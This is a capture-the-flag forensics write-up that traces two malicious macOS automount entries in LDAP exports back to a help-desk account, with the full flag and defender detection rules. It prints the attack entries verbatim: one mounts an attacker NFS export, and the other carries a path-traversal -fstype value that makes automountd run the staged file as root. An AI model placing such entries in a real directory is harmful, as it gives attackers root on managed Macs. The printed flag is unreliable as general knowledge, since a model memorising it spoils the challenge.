---
title: "rosetta i"
ctf: "niteCTF 2026"
date: 2026-12-13
category: dfir
difficulty: medium
points: 50
flag_format: "nite{username_automountKey_CVE-XXXX-XXXXX_timestamp_traversalpayload}"
---

# rosetta i

> *Jonathan Whitfield, a senior systems administrator at Haldenbrook, reported to the SOC that his Mac had become unresponsive and several files appeared to be missing from his home directory… the team preserved exports from the organization's LDAP directory server along with a forensic image of Jonathan's Mac.*

## TL;DR

The evidence is a 20 GB archive: a forensic image of the Mac plus three LDAP exports, about 52 KB of text. Four of the five questions are about **who changed the directory, and how**, so I worked only on the LDAP exports.

After unfolding the LDIF correctly, 43 entries written by `cn=admin` in one setup batch form a clean baseline, which leaves **two outliers**. Both are `auto_home` automount keys, written by a help-desk account at the same second:
- **`k.novak`** mounts the attacker's NFS export, which puts a file at `/home/k.novak/p`;
- **`s.pierce`** has an `-fstype` containing `../../../home/k.novak/p`. That is a path traversal in macOS `automountd`'s mount-helper lookup (**CVE-2026-84568**), so root runs the attacker's file.

Flag: `nite{m.ortiz_s.pierce_CVE-2026-84568_20261127083000Z_nfs/../../../home/k.novak/p}`

---

## 1. Background

### 1.1 Directory services and macOS automount

Organisations keep users, groups and other configuration in a **directory server** (LDAP). Macs bound to the directory read their **automount maps** from it as well:
- `auto_master` maps mount points to maps. Here `/home` → `auto_home` and `/shared` → `auto_shared`.
- `auto_home` maps a key (normally a username) to what to mount at `/home/<key>`:

```
automountKey: j.whitfield
automountInformation: -fstype=nfs,rw,soft,intr 192.168.72.2:/export/home/j.whitfield
```

The daemon `automountd` runs **as root** and mounts **on demand**. Nothing is mounted until some process touches `/home/<key>`; then it looks up the key and mounts what the entry says. Anyone who can **write the map** therefore decides what root mounts, and how, on every Mac that uses the directory.

### 1.2 How a "file system type" becomes a program

To mount type `X`, the system runs a **mount helper** for `X`, a program whose path is built from a fixed location plus the type name (in the style of `/sbin/mount_X`). If the type string isn't validated, it's a classic **CWE-22 path traversal**: a type such as `nfs/../../../somewhere/file` makes the "helper" path climb out of the helper directory and point at any file. That is the bug class this challenge is about.

### 1.3 LDIF and its two traps

LDAP exports use **LDIF** (RFC 2849): one `attribute: value` per line, with entries separated by blank lines.
- **Line folding:** long lines are wrapped, and a continuation line starts with **one space**. A DN or an IP address can be split across two lines.
- **`attr:: value`** (double colon) means the value is base64.

OpenLDAP also writes **operational attributes** that the server maintains itself, not the person editing (RFC 4512): `creatorsName`, `createTimestamp`, `modifiersName`, `modifyTimestamp`. These are a **built-in audit trail**: who wrote each entry, and when.

---

## 2. Triage: let the questions choose the evidence

| Question | Where a defender would look |
|---|---|
| Account used to make the unauthorized changes | directory server: who wrote the entries |
| Automount entry used for execution | directory server: automount maps live in LDAP |
| CVE exploited | public advisories, once the technique is known |
| Timestamp of the malicious entries | directory server: operational timestamps |
| Path traversal payload | the malicious entry itself |

Four of the five answers live in the directory. 7-Zip can extract one folder from an archive, so I took only `ldap_logs/`:

```
haldenbrook-autohome.ldif     11 KB    the auto_home map
haldenbrook-directory.ldif    12 KB    ou=People (user accounts)
haldenbrook-full.ldif         29 KB    everything
```

That's 52 KB of text out of a 20 GB archive. The disk image can wait for *rosetta ii*.

---

## 3. The fold trap, measured

My first instinct was `grep`:

```bash
grep -c '^dn:' haldenbrook-autohome.ldif                  # 18 entries
grep -c '^dn:.*dc=internal$' haldenbrook-autohome.ldif    # 7   ← only 7 of 18 end correctly?
```

A count that makes no sense means the *view* of the data is wrong, not the data. The raw file showed folding:

```
dn: automountKey=s.pierce,automountMapName=auto_home,dc=haldenbrook,dc=interna
 l
automountInformation: -fstype=nfs/../../../home/k.novak/p,rw,soft,intr 192.168
 .72.100:/tmp
```

`haldenbrook-full.ldif` has 34 folded lines and the auto_home file has 29. The fold that matters splits **the attacker's IP**: a plain `grep 192.168.72.100` finds only **one of the two** malicious entries. Unfolding first is one regex:

```python
text = re.sub(r"\n ", "", text)       # RFC 2849: newline + single space = continuation
```

After unfolding and de-duplicating by DN across the three files, there are **45 unique entries**.

---

## 4. Baseline first, then outliers

Before hunting for bad entries, I described what normal looks like. The operational attributes of all 45 entries:

![createTimestamp of every entry](images/fig1_timeline.png)

The directory was built in **one scripted batch** by `cn=admin` on 2026-04-15, from 12:00:00 to 12:03:00: containers, then people and groups, then maps, then 15 home-directory keys. Every legitimate `auto_home` entry has the same shape:

```
-fstype=nfs,rw,soft,intr 192.168.72.2:/export/home/<user>       creatorsName: cn=admin
```

Against such a uniform baseline, the right filter is **"written by anyone other than `cn=admin`"**:

```python
rogue = [e for e in entries.values() if e["modifiersName"][0].split(",")[0] != "cn=admin"]
```

It returns exactly two entries:

```
dn: automountKey=k.novak,automountMapName=auto_home,dc=haldenbrook,dc=internal
automountInformation: -fstype=nfs,dev,rw,soft,intr 192.168.72.100:/export/c8x
creatorsName / modifiersName: uid=m.ortiz,ou=People,dc=haldenbrook,dc=internal
createTimestamp / modifyTimestamp: 20261127083000Z

dn: automountKey=s.pierce,automountMapName=auto_home,dc=haldenbrook,dc=internal
automountInformation: -fstype=nfs/../../../home/k.novak/p,rw,soft,intr 192.168.72.100:/tmp
creatorsName / modifiersName: uid=m.ortiz,ou=People,dc=haldenbrook,dc=internal
createTimestamp / modifyTimestamp: 20261127083000Z
```

A finding should rest on more than one signal. These two entries differ from the baseline in five independent ways:

| Signal | Baseline | Outliers |
|---|---|---|
| Author | `cn=admin` | `uid=m.ortiz`, whose `description` is *"IT Help Desk - Level 2"* |
| Time | 2026-04-15 12:00–12:03 | 2026-11-27 08:30:00, both in the same second |
| NFS server | `192.168.72.2` (the real file server) | `192.168.72.100` |
| Key ↔ user | each key is one of the 15 accounts in `ou=People` | neither `k.novak` nor `s.pierce` exists |
| Options | `-fstype=nfs,rw,soft,intr` | `k.novak` adds `dev`; `s.pierce`'s fstype contains `../../../` |

---

## 5. Reconstructing the attack

Why two entries? A traversal in the helper path lets the attacker run **an existing file** as root. But the attacker's program isn't on the Mac yet. So the attack needs two stages, and each entry is one of them:

![Attack chain](images/fig2_chain.png)

1. **Staging: `k.novak`.** Accessing `/home/k.novak` makes `automountd` mount `192.168.72.100:/export/c8x`, an export the attacker controls. Any file they put there, here `p`, now exists on the victim at **`/home/k.novak/p`**. (The extra `dev` option allows device files on that mount, which the legitimate entries don't do. The questions don't depend on it.)
2. **Execution: `s.pierce`.** Accessing `/home/s.pierce` makes `automountd` resolve a helper for type `nfs/../../../home/k.novak/p`. The `../` segments climb out of the helper directory, and the helper becomes `/home/k.novak/p`, executed **as root**. The remote `192.168.72.100:/tmp` is presumably there only so the entry still looks like a well-formed NFS map entry.

Both are triggered **by access, not by a click**. A Finder window, shell completion or Spotlight indexing touching `/home/*` is enough, which fits "my Mac became unresponsive and files went missing". So the **automount entry used for execution** is `s.pierce`; `k.novak` only delivers the payload.

## 6. Naming the CVE

I knew the technique precisely (macOS, automountd, `-fstype`, path traversal, directory-server attacker), so the search was narrow. It led to **CVE-2026-84568**:
- CWE-22, CVSS 7.8, published 14 Sep 2026;
- fixed in macOS Sequoia 15.8, Tahoe 26.7 and Golden Gate 27;
- *"an attacker with control of a network directory server may be able to execute arbitrary code with root privileges."*

The precondition, control of the directory server, is exactly what the help-desk account had. The same advisory batch has a Gatekeeper bug (CVE-2026-84570); it doesn't fit the technique, so I ruled it out.

## 7. Building the flag, and one wrong guess

| Field | Value | Evidence |
|---|---|---|
| username | `m.ortiz` | `creatorsName`/`modifiersName` of both entries |
| automountKey | `s.pierce` | the execution stage (section 5) |
| CVE | `CVE-2026-84568` | technique + precondition match |
| timestamp | `20261127083000Z` | `createTimestamp` = `modifyTimestamp`, both entries |
| payload | `nfs/../../../home/k.novak/p` | the full `-fstype` value |

My first submission used `../../../home/k.novak/p`, on the reasoning that `nfs/` is the legitimate part. **Rejected.** On reflection, the payload is what the attacker *wrote into the field*: the whole fstype value. Remove `nfs/` and the exploit no longer exists. The second submission was accepted.

---

## 8. The defender's view

- **Root cause is an ACL, not only a CVE.** A Level 2 help-desk account could write `automountMapName=auto_home`. Patch macOS, but also restrict writes to the automount subtree to a small admin group.
- **Credential hygiene.** In the export, `m.ortiz` is the **only** account with a `userPassword` attribute, and it is stored reversibly: base64 of a guessable role-and-year style password, not a salted hash. That is a plausible way into the account, and it's worth checking the server's bind logs for `uid=m.ortiz` around 2026-11-27 08:30Z.
- **Detection rules that would have fired:**
  - any write to automount entries by an identity other than the provisioning account;
  - `automountInformation` whose `-fstype=` is not exactly one of an allowlist (`nfs`, `smbfs`, …), or that contains `/` or `..`;
  - NFS servers outside the known file-server set (`192.168.72.2`);
  - automount keys that don't match any account in `ou=People`.
- **Where to look next on the Mac (rosetta ii):** `automountd` activity in the unified logs around the trigger time, mount records for `/home/k.novak`, and the executed file `p`.

## 9. Takeaways

- **Let the questions choose the evidence.** Four of five answers lived in 52 KB of text, not in the 20 GB image.
- **A count that makes no sense is a parsing bug.** "7 of 18 DNs end in `dc=internal`" exposed LDIF folding, which would otherwise have hidden one of the two malicious entries from a grep for the IP.
- **Operational attributes are a free audit log.** `creatorsName` and `createTimestamp` answered two questions directly.
- **Baseline first, then outliers, then corroborate.** A uniform batch made the anomaly filter trivial, and five independent signals made the finding solid.
- **Think in stages.** A traversal to an executable needs the executable to be there first, which explains why there are two entries and which one is "used for execution".
- **Submit the artefact, not your interpretation of it.** The payload is the full field value.

## Appendix

`scripts/solve.py` (about 40 lines): `python3 -I solve.py path/to/ldap_logs/` unfolds the LDIF, de-duplicates entries by DN, prints every entry not written by `cn=admin` and assembles the flag. References:
- RFC 2849 (LDIF), RFC 4512 (LDAP models: operational attributes)
- Apple `automount(8)`, `auto_master(5)`
- MITRE CWE-22: Improper Limitation of a Pathname to a Restricted Directory
